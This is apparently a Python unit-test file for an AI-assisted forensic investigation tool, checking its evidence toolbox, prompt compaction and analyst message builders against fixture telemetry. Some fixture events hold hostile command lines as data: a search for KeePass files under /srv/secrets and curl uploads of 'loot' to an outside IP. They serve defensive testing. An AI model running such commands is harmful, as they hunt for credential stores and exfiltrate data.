from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from submission_agent.context import (
    build_adjudicator_process_tree_bundle,
    build_ta_specialist_messages,
    compact_messages,
    select_skills_for_scenario,
)
from submission_agent.env import CrossScenarioBaseline, EntityCluster, ScenarioEntityGraph
from submission_agent.orchestration.ledger import InvestigationLedger, StepHypothesis
from submission_agent.schema import NormalizedEvent
from submission_agent.tools import EvidenceBasket, ForensicToolbox


class TestToolsAndContext(unittest.TestCase):
    def _build_fixture_graph(self, root: Path) -> ScenarioEntityGraph:
        data_dir = root / "data"
        hdir = data_dir / "LNX-01"
        hdir.mkdir(parents=True)
        long_cmd = "find /srv/secrets -type f -name '*.kdbx' && " + " ".join(f"--arg{i}=val{i}" for i in range(60))
        ecar_lines = [
            json.dumps(
                {
                    "timestamp_ms": 1704100000000,
                    "hostname": "LNX-01",
                    "object": "PROCESS",
                    "action": "CREATE",
                    "objectID": "o1",
                    "pid": 100,
                    "principal": "bob",
                    "properties": {"image_path": "/usr/bin/find", "command_line": long_cmd},
                }
            ),
            json.dumps(
                {
                    "timestamp_ms": 1704100010000,
                    "hostname": "LNX-01",
                    "object": "USER_SESSION",
                    "action": "LOGOUT",
                    "pid": 100,
                    "principal": "bob",
                    "properties": {"command_line": "raw_only_marker_xyz"},
                }
            ),
        ]
        (hdir / "ecar.json").write_text("\n".join(ecar_lines) + "\n", encoding="utf-8")
        idx = {
            "p1": {"filepath": "data/LNX-01/ecar.json", "linenumber": 1},
            "p2": {"filepath": "data/LNX-01/ecar.json", "linenumber": 2},
        }
        idx_path = root / "Label_Index.json"
        idx_path.write_text(json.dumps(idx), encoding="utf-8")
        return ScenarioEntityGraph.build(
            scenario_name="t-tools",
            index_path=idx_path,
            data_dir=data_dir,
            baseline=CrossScenarioBaseline(num_online_scenarios=1),
        )

    def test_eight_tools_store_search_read_detail_and_rollback(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            graph = self._build_fixture_graph(Path(tmp))
            basket = EvidenceBasket(graph)
            toolbox = ForensicToolbox(graph, basket)

            self.assertEqual(len(toolbox.registry.tool_names()), 8)
            self.assertIn("read_event_detail", toolbox.registry.tool_names())

            self.assertNotIn("p2", graph.events)
            self.assertTrue(graph.store.has_pid("p2"))

            res_search = toolbox.execute_batch(
                [{"tool": "search_indicator", "args": {"indicator": "raw_only_marker_xyz"}}],
                max_calls=2,
            )
            self.assertEqual(res_search.executed_calls, 1)
            self.assertIn("RAW_STORE", res_search.rendered_text)
            self.assertIn("p2", basket.pid_to_alias)

            res_dup = toolbox.execute_batch(
                [{"tool": "search_indicator", "args": {"indicator": "raw_only_marker_xyz"}}],
                max_calls=2,
            )
            self.assertEqual(res_dup.cached_calls, 1)

            a1 = basket.register_event("p1")
            res_detail = toolbox.execute_batch(
                [{"tool": "read_event_detail", "args": {"alias": a1, "max_chars": 2400}}],
                max_calls=2,
            )
            self.assertIn("--arg59=val59", res_detail.rendered_text)

            res_trunc = toolbox.execute_batch(
                [{"tool": "search_host_timeline", "args": {"host": "lnx-01", "center_ts": 1704100005.0, "window_seconds": 60}}],
                max_calls=1,
                max_total_chars=180,
            )
            self.assertIn("truncated at batch char limit", res_trunc.rendered_text)

    def test_progressive_skills_and_compactor_and_ta_pool_promotion(self) -> None:
        skills_lnx = select_skills_for_scenario({"auditd": 100, "syslog": 50}, ["LINUX_SUDO_IMP"])
        ids = [s.skill_id for s in skills_lnx]
        self.assertIn("linux_persist_ssh", ids)
        self.assertIn("benign_ops_guard", ids)

        ledger = InvestigationLedger()
        ledger.add_hypothesis(StepHypothesis(step_id="H1", summary="exfil", core_aliases=["E7"]))
        msgs = [
            {"role": "system", "content": "sys"},
            {"role": "user", "content": "init"},
            {"role": "assistant", "content": "q1"},
            {"role": "user", "content": "noise line\n" * 400 + "  E7 | eCAR | h1 | cmd=curl -T secret\n" + "noise\n" * 400},
            {"role": "assistant", "content": "q2"},
            {"role": "user", "content": "latest"},
        ]
        compacted = compact_messages(msgs, ledger=ledger, max_total_chars=2500)
        joined = "\n".join(m["content"] for m in compacted)
        self.assertIn("E7 | eCAR", joined)
        self.assertIn("LEDGER_MEMORY", joined)

        graph = ScenarioEntityGraph("ta-promo")
        confirmed: list[str] = []
        for i in range(150):
            pid = f"e-{i}"
            ev = NormalizedEvent(
                physical_id=pid,
                filepath="data/H1/ecar.json",
                linenumber=i + 1,
                source_type="ecar",
                host="h1",
                timestamp=1704100000.0 + i,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                image_path="/usr/bin/echo",
                command_line=f"echo {i}",
            )
            graph.events[pid] = ev
            confirmed.append(pid)
        tail_pid = "e-exfil-tail"
        graph.events[tail_pid] = NormalizedEvent(
            physical_id=tail_pid,
            filepath="data/H1/ecar.json",
            linenumber=999,
            source_type="ecar",
            host="h1",
            timestamp=1704109999.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/usr/bin/curl",
            command_line="curl -T /tmp/loot.tar.gz http://198.51.100.88/up",
        )
        confirmed.append(tail_pid)
        basket = EvidenceBasket(graph)
        ta_msgs = build_ta_specialist_messages(
            graph=graph,
            basket=basket,
            confirmed_ids=confirmed,
            attack_summary="exfil",
            pid_to_clusters={},
            max_events=40,
        )
        self.assertIn("curl -T /tmp/loot.tar.gz", ta_msgs[1]["content"])

        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["h1"],
            start_ts=1704100000.0,
            end_ts=1704100010.0,
            score=5.0,
            event_ids=["e-0", "e-1", "e-2"],
            core_witness_ids=["e-0"],
            ambient_ids=["e-1", "e-2"],
        )
        msgs_pt, _, _, _ = build_adjudicator_process_tree_bundle(
            graph=graph,
            basket=basket,
            confirmed_clusters=[c1],
            extra_pids=[],
            excluded_pids=set(),
            attack_summary="core witness check",
            pid_to_clusters={},
        )
        bundle = msgs_pt[1]["content"]
        self.assertIn("core=1", bundle)
        self.assertIn("echo 0", bundle)
        self.assertNotIn("echo 2", bundle)


if __name__ == "__main__":
    unittest.main()
